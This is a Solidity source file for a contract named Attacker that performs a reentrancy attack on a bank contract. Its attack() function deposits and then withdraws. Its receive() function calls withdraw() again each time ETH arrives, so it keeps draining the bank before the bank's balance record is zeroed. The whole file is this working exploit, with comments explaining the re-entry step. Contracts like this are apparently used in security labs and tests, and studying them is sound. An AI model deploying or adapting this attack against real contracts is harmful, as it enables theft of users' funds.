// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

interface IBank {
    function deposit() external payable;
    function withdraw() external;
}

contract Attacker {
    IBank public immutable bank;

    constructor(address bankAddress) {
        bank = IBank(bankAddress);
    }

    function attack() external payable {
        bank.deposit{value: msg.value}();
        bank.withdraw();
    }

    receive() external payable {                       // runs every time ETH arrives
        if (address(bank).balance >= msg.value && msg.value > 0) {
            bank.withdraw();                           // re-enter before balance is zeroed
        }
    }
}
